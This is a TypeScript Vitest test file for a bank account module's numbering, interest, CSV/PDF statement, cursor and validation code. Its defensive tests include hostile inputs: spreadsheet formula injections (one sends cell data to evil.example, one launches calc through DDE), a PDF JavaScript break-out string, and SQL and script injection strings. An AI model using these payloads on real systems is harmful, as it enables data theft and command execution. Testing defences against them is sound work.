import { describe, expect, it } from 'vitest';
import {
  formatAccountNumberGrouped,
  generateAccountNumber,
  isLuhnValid,
  isValidCustomerAccountNumber,
  luhnCheckDigit,
  maskAccountNumber,
  pseudoIban,
} from '../../src/modules/accounts/accountNumber.js';
import { divRoundHalfEven, toBigInt } from '../../src/modules/accounts/money.js';
import { dailyAccrualMicro, microToMinor } from '../../src/modules/accounts/interest.js';
import { csvDocument, isFormulaLike, numericCell, renderStatementCsv, textCell } from '../../src/modules/accounts/csv.js';
import { buildPdf, escapePdfString, renderStatementPdf, toPdfSafeAscii } from '../../src/modules/accounts/pdf.js';
import { cursorBinding, decodeCursor, encodeCursor, keyValidators } from '../../src/modules/accounts/cursor.js';
import { addMonths, monthsInRange, parseIsoDate, startOfUtcMonth, toIsoDate } from '../../src/modules/accounts/dates.js';
import { containsPattern, escapeLike, SqlParams } from '../../src/modules/accounts/sql.js';
import { nicknameSchema, transactionsQuery } from '../../src/modules/accounts/schemas.js';
import { statementDigest } from '../../src/modules/accounts/statements.js';
import type { StatementModel } from '../../src/modules/accounts/types.js';

describe('account numbers', () => {
  it('computes Luhn check digits (known vectors)', () => {
    expect(luhnCheckDigit('7992739871')).toBe('3');
    expect(isLuhnValid('79927398713')).toBe(true);
    expect(isLuhnValid('79927398710')).toBe(false);
    expect(isLuhnValid('4111111111111111')).toBe(true);
  });

  it('rejects non-digit Luhn input', () => {
    expect(() => luhnCheckDigit('12a4')).toThrow();
    expect(() => luhnCheckDigit('')).toThrow();
    expect(isLuhnValid('1')).toBe(false);
    expect(isLuhnValid('12 34')).toBe(false);
  });

  it('generates valid 12-digit customer numbers outside the internal range', () => {
    const seen = new Set<string>();
    for (let i = 0; i < 500; i++) {
      const n = generateAccountNumber();
      expect(n).toMatch(/^[1-8]\d{11}$/);
      expect(isValidCustomerAccountNumber(n)).toBe(true);
      seen.add(n);
    }
    expect(seen.size).toBe(500);
  });

  it('detects single-digit typos and rejects internal-prefixed numbers', () => {
    const n = generateAccountNumber();
    const last = Number(n[5]);
    const typo = n.slice(0, 5) + String((last + 1) % 10) + n.slice(6);
    expect(isValidCustomerAccountNumber(typo)).toBe(false);
    const internal = '9' + n.slice(1, 11);
    expect(isValidCustomerAccountNumber(internal + luhnCheckDigit(internal))).toBe(false);
  });

  it('is deterministic for an injected RNG', () => {
    const n = generateAccountNumber(() => 1);
    expect(n).toBe('11111111111' + luhnCheckDigit('11111111111'));
  });

  it('masks and formats numbers', () => {
    expect(maskAccountNumber('123456789012')).toBe('****9012');
    expect(formatAccountNumberGrouped('123456789012')).toBe('1234 5678 9012');
  });

  it('produces mod-97 valid pseudo IBANs', () => {
    const iban = pseudoIban('123456789012', '021000089');
    expect(iban).toMatch(/^XS\d{2}\d{20}$/);
    const rearranged = iban.slice(4) + iban.slice(0, 4);
    const numeric = rearranged.replace(/[A-Z]/g, (c) => String(c.charCodeAt(0) - 55));
    let rem = 0;
    for (const ch of numeric) rem = (rem * 10 + Number(ch)) % 97;
    expect(rem).toBe(1);
  });
});

describe('banker rounding and interest math', () => {
  it('rounds half to even', () => {
    expect(divRoundHalfEven(5n, 2n)).toBe(2n);
    expect(divRoundHalfEven(7n, 2n)).toBe(4n);
    expect(divRoundHalfEven(15n, 10n)).toBe(2n);
    expect(divRoundHalfEven(25n, 10n)).toBe(2n);
    expect(divRoundHalfEven(26n, 10n)).toBe(3n);
    expect(divRoundHalfEven(24n, 10n)).toBe(2n);
    expect(divRoundHalfEven(-5n, 2n)).toBe(-2n);
    expect(divRoundHalfEven(-7n, 2n)).toBe(-4n);
    expect(divRoundHalfEven(0n, 3n)).toBe(0n);
    expect(() => divRoundHalfEven(1n, 0n)).toThrow();
    expect(() => divRoundHalfEven(1n, -1n)).toThrow();
  });

  it('computes daily accrual in micro-minor units', () => {
    // 10,000.00 at 4.25% for one day: 1,000,000 * 425 / (10,000 * 365) = 116.43835... cents
    expect(dailyAccrualMicro(1_000_000n, 425)).toBe(116_438_356n);
    expect(dailyAccrualMicro(0n, 425)).toBe(0n);
    expect(dailyAccrualMicro(-500n, 425)).toBe(0n);
    expect(dailyAccrualMicro(1_000_000n, 0)).toBe(0n);
    expect(() => dailyAccrualMicro(1n, -1)).toThrow();
    expect(() => dailyAccrualMicro(1n, 1.5)).toThrow();
  });

  it('rounds monthly totals with banker rounding', () => {
    expect(microToMinor(2_500_000n)).toBe(2n);
    expect(microToMinor(3_500_000n)).toBe(4n);
    expect(microToMinor(3_499_999n)).toBe(3n);
    expect(() => microToMinor(-1n)).toThrow();
  });

  it('a 30-day month at 4.25% on 10,000.00 pays 34.93', () => {
    const micro = dailyAccrualMicro(1_000_000n, 425) * 30n;
    expect(microToMinor(micro)).toBe(3493n);
  });

  it('parses bigint columns strictly', () => {
    expect(toBigInt('123')).toBe(123n);
    expect(toBigInt(null)).toBe(0n);
    expect(() => toBigInt('1e3')).toThrow();
    expect(() => toBigInt(2 ** 60)).toThrow();
  });
});

describe('csv formula-injection defences', () => {
  it.each([
    '=HYPERLINK("http://evil.example?x="&A1,"click")',
    '+1+1',
    '-1+cmd|\' /C calc\'!A0',
    '@SUM(1,1)',
    '\t=1+1',
    '\r=1+1',
    '  =1+1',
    '\uFF1D1+1',
    '\uFF0B1',
  ])('neutralizes %j', (payload) => {
    expect(isFormulaLike(payload)).toBe(true);
    const cell = textCell(payload);
    expect(cell.startsWith(`"'`)).toBe(true);
    expect(cell).not.toMatch(/[\t\r\n]/);
  });

  it.each([
    '\u000b=HYPERLINK("http://evil.example","x")',
    '\u0000=1+1',
    '\u0085+1',
    '\u2028@SUM(1,1)',
    '\u200b=1+1',
    '\ufeff-1+1',
    '\u2003=1+1',
  ])('neutralizes a trigger hidden behind a control/invisible character %j', (payload) => {
    const cell = textCell(payload);
    expect(cell.startsWith(`"'`)).toBe(true);
    expect(cell).not.toMatch(/[\u0000-\u001f\u0085\u2028\u200b\ufeff]/);
  });

  it('strips bidi and zero-width controls that could spoof a cell', () => {
    expect(textCell('Refund \u202Etxt.exe')).toBe('"Refund  txt.exe"');
    expect(textCell('a\u2066b\u2069c')).toBe('"a b c"');
  });

  it('leaves ordinary text alone and doubles quotes', () => {
    expect(textCell('Coffee "shop"')).toBe('"Coffee ""shop"""');
    expect(textCell('Salary')).toBe('"Salary"');
  });

  it('keeps strict numerics numeric, neutralizes look-alikes', () => {
    expect(numericCell('-12.34')).toBe('"-12.34"');
    expect(numericCell('0.00')).toBe('"0.00"');
    expect(numericCell('-1+1')).toBe(`"'-1+1"`);
    expect(numericCell('=1')).toBe(`"'=1"`);
  });

  it('writes CRLF records', () => {
    expect(csvDocument([[{ text: 'a' }, { number: '1.00' }]])).toBe('"a","1.00"\r\n');
  });
});

function sampleModel(lines = 3, description = 'Coffee'): StatementModel {
  return {
    statementId: '11111111-1111-4111-8111-111111111111',
    accountId: '22222222-2222-4222-8222-222222222222',
    accountType: 'checking',
    accountNumberMasked: '****1234',
    accountHolderName: 'Ada (Test) Lovelace\\',
    currency: 'USD',
    periodStart: '2026-03-01',
    periodEndInclusive: '2026-03-31',
    periodLabel: 'March 2026',
    openingBalanceMinor: 1000n,
    closingBalanceMinor: 1000n + BigInt(lines) * -100n,
    totalCreditsMinor: 0n,
    totalDebitsMinor: BigInt(lines) * 100n,
    generatedAt: '2026-04-01T06:00:00.000Z',
    lines: Array.from({ length: lines }, (_, i) => ({
      entryId: String(i + 1),
      transactionId: '33333333-3333-4333-8333-33333333333' + (i % 10),
      postedAt: '2026-03-02T10:00:00.000000Z',
      kind: 'card_auth',
      description,
      amountMinor: -100n,
      balanceAfterMinor: 1000n - BigInt(i + 1) * 100n,
    })),
  };
}

describe('statement csv', () => {
  it('renders header, opening, lines and closing rows', () => {
    const csv = renderStatementCsv(sampleModel(2, '=cmd|calc')).toString('utf8');
    const rows = csv.trimEnd().split('\r\n');
    expect(rows).toHaveLength(5);
    expect(rows[0]).toContain('"Date"');
    expect(rows[1]).toContain('"Opening balance"');
    expect(rows[2]).toContain(`"'=cmd|calc"`);
    expect(rows[2]).toContain('"-1.00"');
    expect(rows[4]).toContain('"Closing balance"');
  });
});

describe('pdf writer', () => {
  it('escapes string delimiters and strips non-ASCII', () => {
    expect(escapePdfString('a(b)c\\')).toBe('a\\(b\\)c\\\\');
    expect(toPdfSafeAscii('Caf\u00e9 \u2014 \u20ac5 \u0007')).toBe('Cafe - EUR5 ?');
  });

  it('produces a structurally valid PDF with a correct xref', () => {
    const pdf = buildPdf([{ runs: [{ x: 10, y: 10, size: 12, font: 'F1', text: 'Hello (world)' }], rules: [] }], {
      title: 'T',
      creationDate: new Date('2026-01-01T00:00:00Z'),
    });
    const s = pdf.toString('latin1');
    expect(s.startsWith('%PDF-1.4\n')).toBe(true);
    expect(s.trimEnd().endsWith('%%EOF')).toBe(true);
    const startxref = Number(/startxref\n(\d+)\n/.exec(s)![1]);
    expect(s.slice(startxref, startxref + 4)).toBe('xref');
    const offsets = [...s.slice(startxref).matchAll(/^(\d{10}) 00000 n $/gm)].map((m) => Number(m[1]));
    offsets.forEach((off, i) => expect(s.slice(off, off + `${i + 1} 0 obj`.length)).toBe(`${i + 1} 0 obj`));
    expect(s).toContain('(Hello \\(world\\)) Tj');
    expect(s).not.toMatch(/\/JavaScript|\/OpenAction|\/Launch|\/URI/);
  });

  it('cannot be broken out of by hostile descriptions', () => {
    const hostile = ') Tj ET /JavaScript << /JS (app.alert(1)) >> BT (';
    const s = renderStatementPdf(sampleModel(1, hostile)).toString('latin1');
    expect(s).not.toMatch(/[^\\]\) Tj ET \/JavaScript/);
    // Every literal string in content streams is balanced once escapes are removed.
    expect(s).toContain('\\) Tj ET /JavaScript');
  });

  it('paginates long statements', () => {
    const s = renderStatementPdf(sampleModel(200)).toString('latin1');
    const count = Number(/\/Type \/Pages \/Kids \[[^\]]*\] \/Count (\d+)/.exec(s)![1]);
    expect(count).toBeGreaterThan(2);
    expect(s).toContain(`page ${count} of ${count}`);
  });
});

describe('pagination cursors', () => {
  const exp = { namespace: 'tx', sort: 'date_desc', binding: cursorBinding(['u', 'a']) };
  const validators = [keyValidators.utcMicros, keyValidators.bigintId];
  const good = encodeCursor('tx', 'date_desc', ['2026-03-01T00:00:00.000000Z', '42'], exp.binding);

  it('round-trips', () => {
    expect(decodeCursor(good, exp, validators)).toEqual(['2026-03-01T00:00:00.000000Z', '42']);
  });

  it('rejects tampering, re-binding, namespace and sort swaps', () => {
    const [body, sig] = good.split('.') as [string, string];
    const forgedBody = Buffer.from(
      JSON.stringify({ v: 1, n: 'tx', s: 'date_desc', k: ['2026-03-01T00:00:00.000000Z', '1'], b: exp.binding }),
    ).toString('base64url');
    const bad = [
      `${forgedBody}.${sig}`,
      `${body}.${sig.slice(0, -1)}${sig.endsWith('A') ? 'B' : 'A'}`,
      `${body}`,
      `${body}.${sig}.x`,
      'not-a-cursor',
      '',
      'a'.repeat(1000),
    ];
    for (const c of bad) expect(() => decodeCursor(c, exp, validators)).toThrow(/Invalid cursor/);
    expect(() => decodeCursor(good, { ...exp, binding: cursorBinding(['u', 'b']) }, validators)).toThrow();
    expect(() => decodeCursor(good, { ...exp, namespace: 'stmt' }, validators)).toThrow();
    expect(() => decodeCursor(good, { ...exp, sort: 'amount_desc' }, validators)).toThrow();
  });

  it('re-validates key shapes even with a valid MAC', () => {
    const c = encodeCursor('tx', 'date_desc', ["1' OR 1=1--", '42'], exp.binding);
    expect(() => decodeCursor(c, exp, validators)).toThrow(/Invalid cursor/);
  });
});

describe('dates and sql helpers', () => {
  it('parses strict dates only', () => {
    expect(toIsoDate(parseIsoDate('2024-02-29'))).toBe('2024-02-29');
    expect(() => parseIsoDate('2026-02-30')).toThrow();
    expect(() => parseIsoDate('2026-1-01')).toThrow();
  });

  it('enumerates months', () => {
    const ms = monthsInRange(new Date('2025-11-15T00:00:00Z'), new Date('2026-02-01T00:00:00Z'), 10).map(toIsoDate);
    expect(ms).toEqual(['2025-11-01', '2025-12-01', '2026-01-01']);
    expect(toIsoDate(addMonths(startOfUtcMonth(new Date('2026-12-31T23:00:00Z')), 1))).toBe('2027-01-01');
  });

  it('escapes LIKE wildcards', () => {
    expect(escapeLike('50%_off\\')).toBe('50\\%\\_off\\\\');
    expect(containsPattern('a%')).toBe('%a\\%%');
  });

  it('allocates placeholders sequentially', () => {
    const p = new SqlParams(['x']);
    expect(p.add(1)).toBe('$2');
    expect(p.add(2)).toBe('$3');
    expect(p.list).toEqual(['x', 1, 2]);
  });
});

describe('input schemas', () => {
  it('normalizes and validates nicknames', () => {
    expect(nicknameSchema.parse('  Rainy   day  fund ')).toBe('Rainy day fund');
    for (const bad of ['', '   ', '<script>', '=1+1', '-x', '@x', 'a\u202Eb', 'x'.repeat(61), 'a"b']) {
      expect(nicknameSchema.safeParse(bad).success, bad).toBe(false);
    }
    expect(nicknameSchema.safeParse('Épargne – été'.replace('–', '-')).success).toBe(true);
  });

  it('validates transaction filters', () => {
    expect(transactionsQuery.safeParse({ sort: 'id; DROP TABLE accounts' }).success).toBe(false);
    expect(transactionsQuery.safeParse({ from: '2026-03-10', to: '2026-03-01' }).success).toBe(false);
    expect(transactionsQuery.safeParse({ from: '2020-01-01', to: '2026-01-01' }).success).toBe(false);
    expect(transactionsQuery.safeParse({ minAmount: '5.00', maxAmount: '1.00' }).success).toBe(false);
    expect(transactionsQuery.safeParse({ minAmount: '-1' }).success).toBe(false);
    expect(transactionsQuery.safeParse({ limit: '101' }).success).toBe(false);
    expect(transactionsQuery.safeParse({ q: 'a\u0000b' }).success).toBe(false);
    expect(transactionsQuery.safeParse({ extra: '1' }).success).toBe(false);
    expect(transactionsQuery.safeParse({ from: 'March 1 2026' }).success).toBe(false);
    const ok = transactionsQuery.parse({ minAmount: '0', maxAmount: '10.5', q: ' rent ', sort: 'amount_asc' });
    expect(ok).toMatchObject({ minAmount: 0n, maxAmount: 1050n, q: 'rent', sort: 'amount_asc', limit: 25 });
  });
});

describe('statement digest', () => {
  it('changes when any line changes', () => {
    const m = sampleModel(2);
    const hdr = { accountId: m.accountId, periodStart: '2026-03-01', periodEnd: '2026-04-01', currency: 'USD' };
    const base = {
      openingMinor: m.openingBalanceMinor,
      closingMinor: m.closingBalanceMinor,
      creditsMinor: 0n,
      debitsMinor: 200n,
      lines: m.lines,
    };
    const d1 = statementDigest(hdr, base);
    const d2 = statementDigest(hdr, { ...base, lines: [{ ...m.lines[0]!, description: 'x' }, m.lines[1]!] });
    expect(d1).toMatch(/^[0-9a-f]{64}$/);
    expect(d1).not.toBe(d2);
  });
});
